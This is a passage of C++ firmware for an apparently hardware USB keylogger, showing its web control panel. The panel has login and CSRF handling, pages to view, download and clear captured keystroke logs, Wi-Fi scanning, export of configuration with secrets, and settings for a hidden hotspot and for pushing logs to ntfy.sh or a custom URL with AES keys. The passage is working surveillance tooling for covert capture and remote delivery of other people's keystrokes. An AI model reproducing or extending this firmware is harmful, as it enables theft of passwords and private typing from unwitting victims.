  String cookie = request->getHeader("Cookie")->value();
  String prefix = String(name) + "=";
  int pos = cookie.indexOf(prefix);
  if (pos < 0) return "";
  pos += prefix.length();
  int end = cookie.indexOf(';', pos);
  return cookie.substring(pos, end < 0 ? cookie.length() : end);
}

bool isAuthenticated(AsyncWebServerRequest* request) {
  if (cfg.setup_complete != "1") return false;
  if (cfg.web_password.length() == 0) return true;
  if (webSessionToken.length() != 32 || webSessionIP != request->client()->remoteIP()) return false;
  if ((long)(millis() - webSessionExpiresAt) >= 0) return false;
  return secureTextEquals(requestCookie(request, "UK_SESSION"), webSessionToken);
}

bool requireCsrf(AsyncWebServerRequest* request) {
  if (webCsrfToken.length() == 32 && secureTextEquals(request->arg("csrf"), webCsrfToken)) return true;
  request->send(403, "text/plain; charset=utf-8", "CSRF 校验失败，请返回设置页重试");
  return false;
}

bool requireAuth(AsyncWebServerRequest* request) {
  if (cfg.setup_complete != "1") {
    request->redirect("/setup");
    return false;
  }
  if (isAuthenticated(request)) return true;
  request->redirect("/login");
  return false;
}

void sendLoginPage(AsyncWebServerRequest* request, const String& error = "") {
  AsyncResponseStream *response = request->beginResponseStream("text/html; charset=utf-8");
  response->addHeader("Cache-Control", "no-store");
  printPageStart(response, "auth_required");
  response->print("<section class='panel'><h2>后台登录</h2><p class='hint'>连接设备热点后，还需输入 Web 访问密码进行二次验证。无需用户名。</p>");
  if (error.length() > 0) {
    response->print("<p style='color:var(--danger)'>");
    response->print(htmlEscape(error));
    response->print("</p>");
  }
  response->print("<form method='POST' action='/login'><div class='field'><label for='login_password'>Web 访问密码</label><input id='login_password' name='password' type='password' autofocus required></div><div class='button-row'><button type='submit'>登录</button></div></form><p class='hint'>密码无法找回。忘记密码时，快速断电重插 5 次（每次不超过 20 秒）可恢复设备设置。</p></section>");
  printPageEnd(response);
  request->send(response);
}

void sendSetupPage(AsyncWebServerRequest* request, const String& error = "") {
  AsyncResponseStream *response = request->beginResponseStream("text/html; charset=utf-8");
  response->addHeader("Cache-Control", "no-store");
  printPageStart(response, "settings");
  response->print("<section class='panel'><h2>首次启动配置</h2><p class='hint'>请先修改默认热点名称和密码。Web 密码可选，设置后进入后台还需二次验证。</p>");
  if (error.length() > 0) {
    response->print("<p style='color:var(--danger)'>");
    response->print(htmlEscape(error));
    response->print("</p>");
  }
  response->print("<form method='POST' action='/setup'><div class='field'><label for='setup_ssid'>热点名称</label><input id='setup_ssid' name='AP_SSID' maxlength='32' required value='");
  response->print(htmlEscape(cfg.AP_SSID));
  response->print("'><p class='hint'>保存并重启后，需要重新连接新热点名称的 Wi-Fi。</p></div><div class='field'><label for='setup_ap_pass'>热点密码（必须修改）</label><input id='setup_ap_pass' name='AP_password' type='password' minlength='8' maxlength='63' required></div><div class='field'><label for='setup_web_pass'>Web 访问密码（可选）</label><input id='setup_web_pass' name='web_password' type='password' minlength='4' maxlength='64'><p class='hint'>留空则连接热点后可直接进入后台。</p></div><p style='color:var(--danger)'>密码一旦忘记无法找回；快速断电重插 5 次（每次不超过 20 秒）可重置设备设置。</p><div class='button-row'><button type='submit'>保存并重启</button></div></form></section>");
  printPageEnd(response);
  request->send(response);
}

bool restoreConfigJson(const String& json, bool includeSecrets, String& error) {
  if (json.length() == 0 || json.length() > 6144 || json.indexOf("\"AP_SSID\"") < 0) {
    error = "不是有效的配置文件";
    return false;
  }
  ::Config updated = cfg;
  String value;
  auto read = [&](const char* key, String& field) {
    if (readJsonString(json, key, value)) field = normalizeConfigString(value);
  };
  read("AP_SSID", updated.AP_SSID);
  read("AP_hidssid", updated.AP_hidssid);
  read("AP_channel", updated.AP_channel);
  read("STA_SSID", updated.STA_SSID);
  read("STA_SSID_2", updated.STA_SSID_2);
  read("STA_SSID_3", updated.STA_SSID_3);
  read("sta_dhcp", updated.sta_dhcp);
  read("sta_ip", updated.sta_ip);
  read("sta_gateway", updated.sta_gateway);
  read("sta_subnet", updated.sta_subnet);
  read("sta_dns", updated.sta_dns);
  read("push_mode", updated.push_mode);
  read("ntfy_server", updated.ntfy_server);
  read("push_url", updated.push_url);
  read("wifi_probe", updated.wifi_probe);
  read("tz_offset", updated.tz_offset);
  read("push_boot", updated.push_boot);
  read("push_interval", updated.push_interval);
  read("push_hmac", updated.push_hmac);
  read("ntp_server", updated.ntp_server);
  read("led_rx_lamps", updated.led_rx_lamps);
  read("led_rx_record", updated.led_rx_record);
  read("log_mode", updated.log_mode);
  read("keyboard_layout", updated.keyboard_layout);
  if (includeSecrets) {
    read("AP_password", updated.AP_password);
    read("STA_password", updated.STA_password);
    read("STA_password_2", updated.STA_password_2);
    read("STA_password_3", updated.STA_password_3);
    read("ntfy_topic", updated.ntfy_topic);
    read("push_token", updated.push_token);
    read("push_key", updated.push_key);
    read("web_password", updated.web_password);
  }
  if (updated.AP_SSID.length() == 0 || updated.AP_SSID.length() > 32 ||
      updated.AP_password.length() < 8 || updated.AP_password.length() > 63) {
    error = "热点名称或密码无效";
    return false;
  }
  if (updated.web_password.length() > 0 && updated.web_password.length() < 4) {
    error = "Web 密码太短";
    return false;
  }
  int channel = atoi(updated.AP_channel.c_str());
  if (channel < 1 || channel > 13) { error = "AP 信道无效"; return false; }
  if (updated.log_mode != "0" && updated.log_mode != "1" && updated.log_mode != "2") {
    error = "记录模式无效"; return false;
  }
  if (updated.push_key.length() > 0) {
    uint8_t key[16];
    if (!hexDecode16(updated.push_key, key)) { error = "AES 密钥无效"; return false; }
  }
  updated.setup_complete = cfg.setup_complete;
  cfg = updated;
  applyGeneratedPushDefaults(currentUniqueID());
  if (!writeConfigFile()) { error = "配置写入失败"; return false; }
  STA_configured = anyStaConfigured();
  push_configured = currentPushConfigured();
  return true;
}

void startWebInterface(){
  webServer.on("/setup", HTTP_GET, [](AsyncWebServerRequest *request){
    if (cfg.setup_complete == "1") { request->redirect("/"); return; }
    sendSetupPage(request);
  });
  webServer.on("/setup", HTTP_POST, [](AsyncWebServerRequest *request){
    if (cfg.setup_complete == "1") { request->redirect("/"); return; }
    String ssid = normalizeConfigString(request->arg("AP_SSID"));
    String apPass = normalizeConfigString(request->arg("AP_password"));
    String webPass = normalizeConfigString(request->arg("web_password"));
    if (ssid.length() == 0 || ssid.length() > 32) { sendSetupPage(request, "热点名称需为 1–32 个字符"); return; }
    if (apPass.length() < 8 || apPass.length() > 63 || apPass == "12345678") {
      sendSetupPage(request, "请设置 8–63 位且不是默认值的新热点密码"); return;
    }
    if (webPass.length() > 0 && (webPass.length() < 4 || webPass.length() > 64)) {
      sendSetupPage(request, "Web 密码需为 4–64 个字符，或留空"); return;
    }
    cfg.AP_SSID = ssid;
    cfg.AP_password = apPass;
    cfg.web_password = webPass;
    cfg.setup_complete = "1";
    if (!writeConfigFile()) { sendSetupPage(request, "配置写入失败，请重试"); return; }
    AsyncResponseStream *response = request->beginResponseStream("text/html; charset=utf-8");
    printPageStart(response, "settings");
    response->print("<section class='panel'><h2>首次配置已保存</h2><p>设备正在重启。请重新连接热点 <strong>");
    response->print(htmlEscape(cfg.AP_SSID));
    response->print("</strong>，然后访问 http://192.168.5.1 。</p><p class='hint'>如已设置 Web 密码，进入后台前还需输入该密码。</p></section>");
    printPageEnd(response);
    request->send(response);
    rebootFlag = true;
  });
  webServer.on("/login", HTTP_GET, [](AsyncWebServerRequest *request){
    if (cfg.setup_complete != "1") { request->redirect("/setup"); return; }
    if (isAuthenticated(request)) { request->redirect("/"); return; }
    sendLoginPage(request);
  });
  webServer.on("/login", HTTP_POST, [](AsyncWebServerRequest *request){
    if (cfg.setup_complete != "1") { request->redirect("/setup"); return; }
    unsigned long now = millis();
    IPAddress ip = request->client()->remoteIP();
    if (loginRate.ip != ip) loginRate = LoginRate();
    loginRate.ip = ip;
    if ((long)(now - loginRate.blockedUntil) < 0) {
      unsigned long left = (loginRate.blockedUntil - now + 999) / 1000;
      sendLoginPage(request, "失败次数过多，请 " + String(left) + " 秒后再试");
      return;
    }
    if (cfg.web_password.length() > 0 && secureTextEquals(request->arg("password"), cfg.web_password)) {
      loginRate.failures = 0;
      loginRate.blockedUntil = 0;
      webSessionToken = randomHex(16);
      webSessionExpiresAt = now + 86400000UL;
      webSessionIP = ip;
      AsyncWebServerResponse *response = request->beginResponse(302, "text/plain", "");
      response->addHeader("Location", "/");
      response->addHeader("Set-Cookie", "UK_SESSION=" + webSessionToken + "; Path=/; Max-Age=86400; HttpOnly; SameSite=Strict");
      response->addHeader("Cache-Control", "no-store");
      request->send(response);
      return;
    }
    if (loginRate.failures < 5) loginRate.failures++;
    if (loginRate.failures >= 5) {
      loginRate.failures = 0;
      loginRate.blockedUntil = now + 300000UL;
      sendLoginPage(request, "连续失败 5 次，已暂停登录 5 分钟");
    } else {
      sendLoginPage(request, "密码错误");
    }
  });
  webServer.on("/logout", HTTP_POST, [](AsyncWebServerRequest *request){
    if (!requireAuth(request) || !requireCsrf(request)) return;
    webSessionToken = "";
    webSessionExpiresAt = 0;
    AsyncWebServerResponse *response = request->beginResponse(302, "text/plain", "");
    response->addHeader("Location", cfg.web_password.length() > 0 ? "/login" : "/");
    response->addHeader("Set-Cookie", "UK_SESSION=; Path=/; Max-Age=0; HttpOnly; SameSite=Strict");
    request->send(response);
  });
  webServer.on("/", HTTP_GET, [](AsyncWebServerRequest *request){
    if (!requireAuth(request)) return;
    sendNoStoreProgmem(request, "text/html; charset=utf-8", HTML_Index);
  });
  webServer.on("/log", HTTP_GET, [](AsyncWebServerRequest *request){
    if (!requireAuth(request)) return;
    serveLogPage(request);
  });
  webServer.on("/log.txt", HTTP_GET, [](AsyncWebServerRequest *request){
    if (!requireAuth(request)) return;
    serveCombinedLog(request, true);
  });
  webServer.on("/logDownload", HTTP_GET, [](AsyncWebServerRequest *request){
    if (!requireAuth(request)) return;
    int slot = request->hasParam("slot") ? request->arg("slot").toInt() : -1;
    String format = request->hasParam("format") ? request->arg("format") : "txt";
    serveLogDownload(request, slot, format);
  });
  webServer.on("/diag.csv", HTTP_GET, [](AsyncWebServerRequest *request){
    if (!requireAuth(request)) return;
    serveDiagCsv(request);
  });
  webServer.on("/ledrx.txt", HTTP_GET, [](AsyncWebServerRequest *request){
    if (!requireAuth(request)) return;
#if LED_RX_ENABLE
    if (!LittleFS.exists(LED_RX_LOG_PATH)) {
      request->send(404, "text/plain; charset=utf-8", "LED 日志不存在");
      return;
    }
    request->send(LittleFS, LED_RX_LOG_PATH, "text/plain; charset=utf-8", true);
#else
    request->send(404, "text/plain", "LED RX disabled");
#endif
  });
  webServer.on("/favicon.ico", HTTP_GET, [](AsyncWebServerRequest *request){request->send_P(200, "image/png", PNG_Favicon, PNG_Favicon_Len);});
  webServer.on("/common.js", HTTP_GET, [](AsyncWebServerRequest *request){sendNoStoreProgmemGzip(request, "application/javascript; charset=utf-8", JS_Common_GZ, JS_Common_GZ_LEN);});
  webServer.on("/generate_204", HTTP_GET, [](AsyncWebServerRequest *request){sendCaptivePortalLanding(request);}); // Captive Portal on Android
  webServer.on("/fwlink", HTTP_GET, [](AsyncWebServerRequest *request){sendCaptivePortalLanding(request);}); // Captive Portal on Windows
  webServer.onNotFound([](AsyncWebServerRequest *request){
    // Captive portal probes (Windows /ncsi.txt, /connecttest.txt, Apple
    // /hotspot-detect.html, Android /gen_204, ...) and any unknown path:
    // redirect to the index page so the OS sign-in popup opens the console
    // directly instead of showing a 404. The index enforces auth itself.
    request->redirect("/");
  });

  webServer.on("/clearConfirm", HTTP_GET, [](AsyncWebServerRequest *request){
    if (!requireAuth(request)) return;
    String target = request->hasParam("target") ? request->arg("target") : "key";
    if (target != "key" && target != "led" && target != "all") target = "key";
    String back = target == "led" ? "/ledrx" : "/log";
    AsyncResponseStream *response = request->beginResponseStream("text/html; charset=utf-8");
    printPageStart(response, "clear_title");
    response->print("<section class='panel'><h2 data-i18n='clear_title'></h2><p data-i18n='clear_message'></p><form method='POST' action='/clear'><input type='hidden' name='target' value='");
    response->print(target);
    response->print("'><input type='hidden' name='csrf' value='");
    response->print(webCsrfToken);
    response->print("'><div class='button-row'><button class='danger' type='submit' data-i18n='yes_delete'></button><a class='button secondary' href='");
    response->print(back);
    response->print("' data-i18n='no'></a></div></form></section>");
    printPageEnd(response);
    request->send(response);
  });
  webServer.on("/clear", HTTP_POST, [](AsyncWebServerRequest *request){
    if (!requireAuth(request) || !requireCsrf(request)) return;
    String target = request->hasParam("target") ? request->arg("target") : "key";
    if (target != "key" && target != "led" && target != "all") target = "key";
    if (target == "key" || target == "all") {
      logFile.close();
      char path[SLOT_PATH_SIZE];
      for (int slot = 1; slot < LOG_SLOT_COUNT; slot++) {
        slotPath(slot, path);
        if (LittleFS.exists(path)) LittleFS.remove(path);
      }
      if (LittleFS.exists("/keyLog.old.txt")) LittleFS.remove("/keyLog.old.txt");
      resetRuntimePushState();
      resetKeyStats();
      logFile = LittleFS.open(logFile_Path, "w");
    }
#if LED_RX_ENABLE
    if (target == "led" || target == "all") {
      if (LittleFS.exists(LED_RX_LOG_PATH)) LittleFS.remove(LED_RX_LOG_PATH);
    ledRxPushPending = false;
    ledRxPushText = "";
    }
#endif
    sendMessagePage(request, "cleared_title", "cleared_message", "back", target == "led" ? "/ledrx" : "/log");
  });

  // /pushTest: MUST NOT call sendPushTestPayload() here — this callback runs
  // inside AsyncTCP's lwIP handler where opening a new outbound TCP socket
  // deadlocks the stack.  Instead, set pushTestPending and return immediately;
  // loop() will do the real work and set pushTestDone.
  // On the first visit we show "Testing…" + meta-refresh (3 s).
  // On the second visit (pushTestDone) we show the result and clear the flag.
  webServer.on("/pushTest", HTTP_GET, [](AsyncWebServerRequest *request){
    if (!requireAuth(request)) return;
    AsyncResponseStream *response = request->beginResponseStream("text/html; charset=utf-8");
    response->addHeader("Cache-Control", "no-store");
    printPageStart(response, "push_test");

    if (pushTestDone) {
      // ── result is ready ─────────────────────────────────────────────────
      bool ok = pushLastDeliveryOK;
      pushTestDone = false;   // consume the result
      response->print("<section class='panel'><h2 data-i18n='");
      response->print(ok ? "push_test_success" : "push_test_failed");
      response->print("'></h2><p class='hint'>");
      response->print("<span data-i18n='status'></span>: ");
      response->print(htmlEscape(pushLastResult));
      if (pushLastFailureReason.length() > 0) {
        response->print("<br><span data-i18n='reason'></span>: ");
        response->print(htmlEscape(pushLastFailureReason));
      }
      if (pushLastWifiSSID.length() > 0) {
        response->print("<br>SSID: ");
        response->print(htmlEscape(pushLastWifiSSID));
      }
      if (pushLastHttpCode != 0) {
        response->print("<br><span data-i18n='http_code'></span>: ");
        response->print(pushLastHttpCode);
      }
      response->print("</p>");
    } else {
      // ── start test (or still running) — respond immediately ─────────────
      if (!pushTestPending) {
        pushTestPending = true;   // loop() will execute the test
      }
      // Auto-refresh every 3 s until pushTestDone becomes true.
      response->print("<meta http-equiv='refresh' content='3;url=/pushTest'>"
                      "<section class='panel'>"
                      "<p class='hint' data-i18n='test_send_hint'></p>"
                      "<p class='hint' style='color:var(--muted)'>&#8987; Testing...</p>");
    }

    response->print("<div class='button-row'>"
                    "<button type='button' onclick=\"location.href='/settings'\" "
                    "data-i18n='back'></button>"
                    "</div></section>");
    printPageEnd(response);
    request->send(response);
  });

  webServer.on("/factoryResetConfirm", HTTP_GET, [](AsyncWebServerRequest *request){
    if (!requireAuth(request)) return;
    AsyncResponseStream *response = request->beginResponseStream("text/html; charset=utf-8");
    printPageStart(response, "factory_reset");
    response->print("<section class='panel'><h2 data-i18n='factory_reset'></h2><p data-i18n='factory_reset_confirm'></p><form method='POST' action='/factoryReset'><input type='hidden' name='csrf' value='");
    response->print(webCsrfToken);
    response->print("'><div class='button-row'><button class='danger' type='submit' data-i18n='factory_reset'></button><a class='button secondary' href='/settings' data-i18n='cancel'></a></div></form></section>");
    printPageEnd(response);
    request->send(response);
  });

  webServer.on("/factoryReset", HTTP_POST, [](AsyncWebServerRequest *request){
    if (!requireAuth(request) || !requireCsrf(request)) return;
    logFile.close();
    const char* files[] = {configFile_Path, versionFile_Path, pushStatePath,
                           "/pushOfs.tmp", "/config.tmp", "/keyLog.old.txt",
                           "/keyStats.txt", "/keyStats.tmp", "/ledRx.seq", "/ledRx.txt",
                           "/ledRx.stats", "/ledRxStats.tmp"};
    for (uint8_t i = 0; i < sizeof(files) / sizeof(files[0]); i++) {
      if (LittleFS.exists(files[i])) LittleFS.remove(files[i]);
    }
    char slotBuf[SLOT_PATH_SIZE];
    for (int s = 0; s < LOG_SLOT_COUNT; s++) {
      slotPath(s, slotBuf);
      if (LittleFS.exists(slotBuf)) LittleFS.remove(slotBuf);
    }
    clearProbeSavedSSID();
#if LED_RX_ENABLE
    ledRxSeq = 0;
    ledRxPushPending = false;
    ledRxPushText = "";
#endif
    resetRuntimePushState();
    webSessionToken = "";
    sendMessagePage(request, "factory_reset", "factory_reset_done", "back_index", "/");
    factoryResetPending = true;
    rebootFlag = true;
  });

  webServer.on("/wifiScan", HTTP_GET, [](AsyncWebServerRequest *request){
    if (!requireAuth(request)) return;
    if (request->hasParam("slot")) {
      int slot = request->arg("slot").toInt();
      if (slot >= 1 && slot <= 3) wifiScanTarget = slot;
    }
    if (request->hasParam("start")) wifiScanState = 1;
    AsyncResponseStream *response = request->beginResponseStream("text/html; charset=utf-8");
    response->addHeader("Cache-Control", "no-store");
    printPageStart(response, "station");
    if (wifiScanState == 1 || wifiScanState == 3) {
      response->print("<meta http-equiv='refresh' content='2;url=/wifiScan'>");
      response->print("<section class='panel'><h2>正在扫描附近 Wi-Fi</h2><p class='hint'>扫描在后台进行，页面每 2 秒刷新。</p></section>");
    } else {
      int count = WiFi.scanComplete();
      response->print("<section class='panel'><h2>选择 Wi-Fi 网络</h2>");
      if (count <= 0) {
        response->print("<p class='hint'>未发现网络。可重新扫描，或返回手动填写 SSID。</p>");
      } else {
        response->print("<div style='overflow-x:auto'><table style='width:100%;border-collapse:collapse'>");
        for (int i = 0; i < count; i++) {
          String ssid = WiFi.SSID(i);
          if (ssid.length() == 0) continue;
          String url = "/settings?preset_ssid=" + urlQueryEncode(ssid) +
                       "&preset_slot=" + String(wifiScanTarget);
          response->print("<tr><td style='padding:9px;border-bottom:1px solid var(--line)'><a href='");
          response->print(htmlEscape(url));
          response->print("' style='color:var(--accent);text-decoration:none'>");
          response->print(htmlEscape(ssid));
          response->print("</a></td><td style='padding:9px;border-bottom:1px solid var(--line);white-space:nowrap'>");
          response->printf("%d dBm / %s / 信道 %d", WiFi.RSSI(i),
                           WiFi.encryptionType(i) == ENC_TYPE_NONE ? "开放" : "加密",
                           WiFi.channel(i));
          response->print("</td></tr>");
        }
        response->print("</table></div>");
      }
      response->print("<p class='hint'>点击 SSID 回填到优先级 ");
      response->print(wifiScanTarget);
      response->print("，再填写密码。扫描期间 STA 可能短暂断开。</p><div class='button-row'><a class='button secondary' href='/wifiScan?start=1'>重新扫描</a><a class='button secondary' href='/settings' data-i18n='back'></a></div></section>");
    }
    printPageEnd(response);
    request->send(response);
  });

  webServer.on("/wifiTest", HTTP_POST, [](AsyncWebServerRequest *request){
    if (!requireAuth(request) || !requireCsrf(request)) return;
    String ssid = normalizeConfigString(request->arg("ssid"));
    String password = normalizeConfigString(request->arg("password"));
    if (ssid.length() == 0 || ssid.length() > 32 ||
        (password.length() > 0 && password.length() < 8) || password.length() > 63) {
      request->send(400, "text/plain; charset=utf-8", "SSID 或密码格式不正确");
      return;
    }
    if (wifiTestPhase == WIFI_TEST_START || wifiTestPhase == WIFI_TEST_CONNECTING) {
      request->send(409, "text/plain; charset=utf-8", "已有连接测试正在进行");
      return;
    }
    wifiTestSSID = ssid;
    wifiTestPassword = password;
    wifiTestPhase = WIFI_TEST_START;
    request->redirect("/wifiTest");
  });

  webServer.on("/wifiTest", HTTP_GET, [](AsyncWebServerRequest *request){
    if (!requireAuth(request)) return;
    AsyncResponseStream *response = request->beginResponseStream("text/html; charset=utf-8");
    response->addHeader("Cache-Control", "no-store");
    printPageStart(response, "station");
    response->print("<section class='panel'><h2>路由器连接测试</h2>");
    if (wifiTestPhase == WIFI_TEST_START || wifiTestPhase == WIFI_TEST_CONNECTING) {
      response->print("<meta http-equiv='refresh' content='2;url=/wifiTest'>");
      response->print("<p class='hint'>正在测试 ");
      response->print(htmlEscape(wifiTestSSID));
      response->print("，最多等待 15 秒。测试凭据不会保存。</p>");
    } else if (wifiTestPhase == WIFI_TEST_DONE) {
      bool ok = wifiTestResult == WL_CONNECTED;
      response->print("<h3 style='color:");
      response->print(ok ? "var(--accent)" : "var(--danger)");
      response->print("'>");
      response->print(ok ? "测试成功" : "测试失败");
      response->print("</h3><div class='status-list'><div class='status-item'><div class='status-label'>SSID</div><div class='status-value'>");
      response->print(htmlEscape(wifiTestSSID));
      response->print("</div></div><div class='status-item'><div class='status-label'>结果</div><div class='status-value'>");
      response->print(wifiTestResult == WL_DISCONNECTED ? "连接超时（15 秒）" : wifiStatusText(wifiTestResult));
      if (ok) {
        response->print("</div></div><div class='status-item'><div class='status-label'>IP / RSSI</div><div class='status-value'>");
        response->print(wifiTestIP);
        response->print(" / ");
        response->print(wifiTestRSSI);
        response->print(" dBm");
      }
      response->print("</div></div></div><p class='hint'>测试网络未保存，设备已尝试恢复原配置网络。</p>");
    } else {
      response->print("<p class='hint'>请从设置页选择网络并点击“测试连接”。</p>");
    }
    response->print("<div class='button-row'><a class='button secondary' href='/settings' data-i18n='back'></a></div></section>");
    printPageEnd(response);
    request->send(response);
  });

  webServer.on("/configExport", HTTP_GET, [](AsyncWebServerRequest *request){
    if (!requireAuth(request)) return;
    bool includeSecrets = request->arg("include_secrets") == "1";
    File file = LittleFS.open("/configExport.tmp", "w");
    if (!file) { request->send(500, "text/plain", "导出失败"); return; }
    file.write('{');
    writeConfigFields(file, includeSecrets);
    file.write('}');
    file.close();
    file = LittleFS.open("/configExport.tmp", "r");
    if (!file) { request->send(500, "text/plain", "导出失败"); return; }
    AsyncResponseStream *response = request->beginResponseStream("application/json; charset=utf-8");
    response->addHeader("Content-Disposition", includeSecrets ?
                        "attachment; filename=usbkeylogger-config-with-secrets.json" :
                        "attachment; filename=usbkeylogger-config.json");
    while (file.available()) response->write(file.read());
    file.close();
    LittleFS.remove("/configExport.tmp");
    request->send(response);
  });

  webServer.on("/configRestore", HTTP_POST, [](AsyncWebServerRequest *request){
    if (!requireAuth(request) || !requireCsrf(request)) return;
    String json;
    File file = LittleFS.open("/configRestore.tmp", "r");
    if (file) {
      if (file.size() <= 6144) {
        json.reserve(file.size() + 1);
        while (file.available()) json += (char)file.read();
      }
      file.close();
    }
    LittleFS.remove("/configRestore.tmp");
    bool includeSecrets = request->arg("include_secrets") == "1";
    String error;
    configRestoreSuccess = configRestoreError.length() == 0 &&
                           restoreConfigJson(json, includeSecrets, error);
    if (configRestoreError.length() > 0) error = configRestoreError;
    AsyncResponseStream *response = request->beginResponseStream("text/html; charset=utf-8");
    printPageStart(response, "settings");
    response->print("<section class='panel'><h2>");
    response->print(configRestoreSuccess ? "配置恢复成功" : "配置恢复失败");
    response->print("</h2>");
    if (!configRestoreSuccess) response->print("<p style='color:var(--danger)'>" + htmlEscape(error) + "</p>");
    else response->print("<p>配置已原子写入，设备正在重启。</p>");
    response->print("<div class='button-row'><a class='button secondary' href='/settings' data-i18n='back'></a></div></section>");
    printPageEnd(response);
    request->send(response);
    if (configRestoreSuccess) rebootFlag = true;
  }, [](AsyncWebServerRequest *request, String filename, size_t index, uint8_t *data, size_t len, bool final){
    if (!isAuthenticated(request) || !secureTextEquals(request->arg("csrf"), webCsrfToken)) return;
    if (index == 0) {
      configRestoreError = "";
      File file = LittleFS.open("/configRestore.tmp", "w");
      if (file) file.close();
    }
    if (configRestoreError.length() > 0) return;
    if (index + len > 6144) {
      configRestoreError = "配置文件超过 6 KB";
      LittleFS.remove("/configRestore.tmp");
      return;
    }
    File file = LittleFS.open("/configRestore.tmp", "a");
    if (!file || file.write(data, len) != len) configRestoreError = "临时文件写入失败";
    if (file) file.close();
  });

  // ── Settings page: tabbed (General + Push + System) ─────────────────
  webServer.on("/settings", HTTP_GET, [](AsyncWebServerRequest *request){
    if (!requireAuth(request)) return;
    settingsPresetSSID = request->hasParam("preset_ssid") ? request->arg("preset_ssid") : "";
    settingsPresetSlot = request->hasParam("preset_slot") ? request->arg("preset_slot").toInt() : 0;
    if (wifiScanState == 2) { WiFi.scanDelete(); wifiScanState = 0; }
    sendNoStoreProgmem(request, "text/html; charset=utf-8", HTML_Settings);
  });
  webServer.on("/settings", HTTP_POST, [](AsyncWebServerRequest *request){
    if (!requireAuth(request)) return;
    if(request->hasParam("save")){
      if (!requireCsrf(request)) return;
      // Validate all settings (wifi + push) in one pass
      String validationError = validateWifiSettings(request);
      if (validationError.length() == 0) {
        validationError = validatePushSettings(request);
      }
      if (validationError.length() > 0) {
        AsyncResponseStream *response = request->beginResponseStream("text/html; charset=utf-8");
        printPageStart(response, "settings");
        response->print("<section class='panel'><p style='color:var(--danger)'>");
        response->print(htmlEscape(validationError));
        response->print("</p><div class='button-row'><button type='button' onclick=\"location.href='/settings'\" data-i18n='back'></button></div></section>");
        printPageEnd(response);
        request->send(response);
        return;
      }
      // ── Save wifi / general fields ──
      cfg.AP_SSID     = normalizeConfigString(request->arg("AP_SSID"));
      cfg.AP_password = normalizeConfigString(request->arg("AP_password"));
      cfg.AP_hidssid  = normalizeConfigString(request->arg("AP_hidssid"));
      cfg.AP_channel  = normalizeConfigString(request->arg("AP_channel"));
      cfg.STA_SSID    = normalizeConfigString(request->arg("STA_SSID"));
      cfg.STA_password= normalizeConfigString(request->arg("STA_password"));
      cfg.STA_SSID_2  = normalizeConfigString(request->arg("STA_SSID_2"));
      cfg.STA_password_2 = normalizeConfigString(request->arg("STA_password_2"));
      cfg.STA_SSID_3  = normalizeConfigString(request->arg("STA_SSID_3"));
      cfg.STA_password_3 = normalizeConfigString(request->arg("STA_password_3"));
      cfg.sta_dhcp    = (request->arg("sta_dhcp") == "0") ? "0" : "1";
      cfg.sta_ip      = normalizeConfigString(request->arg("sta_ip"));
      cfg.sta_gateway = normalizeConfigString(request->arg("sta_gateway"));
      cfg.sta_subnet  = normalizeConfigString(request->arg("sta_subnet"));
      if (cfg.sta_subnet.length() == 0) cfg.sta_subnet = "255.255.255.0";
      cfg.sta_dns     = normalizeConfigString(request->arg("sta_dns"));
      STA_configured  = anyStaConfigured();
      cfg.tz_offset   = normalizeConfigString(request->arg("tz_offset"));
      if (cfg.tz_offset.length() == 0) cfg.tz_offset = "0";
      // ── Save push fields ──
      String oldPushMode = cfg.push_mode;
      String oldNtfyTopic = cfg.ntfy_topic;
      String oldNtfyServer = cfg.ntfy_server;
      String oldPushUrl = cfg.push_url;
      String oldPushToken = cfg.push_token;
      String oldPushKey = cfg.push_key;

      cfg.push_mode   = request->hasParam("push_mode") ? normalizeConfigString(request->arg("push_mode")) : "0";
      cfg.ntfy_topic  = normalizeConfigString(request->arg("ntfy_topic"));
      cfg.ntfy_server = forceHttpUrl(request->arg("ntfy_server"));
      if (cfg.ntfy_server.length() == 0) cfg.ntfy_server = "http://ntfy.sh";
      cfg.push_url    = forceHttpUrl(request->arg("push_url"));
      cfg.push_token  = normalizeConfigString(request->arg("push_token"));
      cfg.push_key    = normalizeConfigString(request->arg("push_key"));
      cfg.push_hmac   = (request->arg("push_hmac") == "1") ? "1" : "0";
      cfg.wifi_probe    = (request->arg("wifi_probe") == "1") ? "1" : "0";
      cfg.led_rx_lamps  = (request->arg("led_rx_lamps") == "2") ? "2" : "3";
      cfg.led_rx_record = (request->arg("led_rx_record") == "0") ? "0" : "1";
      cfg.log_mode      = request->arg("log_mode");
      if (cfg.log_mode != "1" && cfg.log_mode != "2") cfg.log_mode = "0";
      cfg.keyboard_layout = request->arg("keyboard_layout");
      if (cfg.keyboard_layout != "uk" && cfg.keyboard_layout != "de" && cfg.keyboard_layout != "fr") cfg.keyboard_layout = "us";
      cfg.push_boot     = (request->arg("push_boot") == "1") ? "1" : "0";
      String intervalStr = request->arg("push_interval");
      intervalStr.trim();
      long intervalVal = atol(intervalStr.c_str());
      if (intervalVal < 0) intervalVal = 0;
      cfg.push_interval = String(intervalVal);
      cfg.ntp_server    = normalizeConfigString(request->arg("ntp_server"));
      if (cfg.ntp_server.length() == 0) cfg.ntp_server = "pool.ntp.org";
      cfg.web_password  = normalizeConfigString(request->arg("web_password"));
      applyGeneratedPushDefaults(currentUniqueID());
      bool pushSettingsChanged = oldPushMode != cfg.push_mode ||
                                 oldNtfyTopic != cfg.ntfy_topic ||
                                 oldNtfyServer != cfg.ntfy_server ||
                                 oldPushUrl != cfg.push_url ||
                                 oldPushToken != cfg.push_token ||
                                 oldPushKey != cfg.push_key;
      push_configured = currentPushConfigured();
      if (pushSettingsChanged) {
        if (push_configured) {
          resetPushStateForRepush();
        } else {
          resetRuntimePushState();
          pushLastResult = "已禁用";
        }
      }
      writeConfigFile();

      AsyncResponseStream *response = request->beginResponseStream("text/html; charset=utf-8");
      printPageStart(response, "settings");
      response->print("<section class='panel'><p data-i18n='config_saved'></p><div class='button-row'><button type='button' onclick=\"location.href='/'\" data-i18n='back_index'></button></div></section>");
      printPageEnd(response);
      request->send(response);
      rebootFlag = true;
    }
    else sendNoStoreProgmem(request, "text/html; charset=utf-8", HTML_Settings);
  });

  webServer.on("/reboot", HTTP_GET, [](AsyncWebServerRequest *request){
    if (!requireAuth(request)) return;
    AsyncResponseStream *response = request->beginResponseStream("text/html; charset=utf-8");
    printPageStart(response, "reboot");
    response->print("<section class='panel'><h2 data-i18n='reboot'></h2><p>确认重启设备？</p><form method='POST' action='/reboot'><input type='hidden' name='csrf' value='");
    response->print(webCsrfToken);
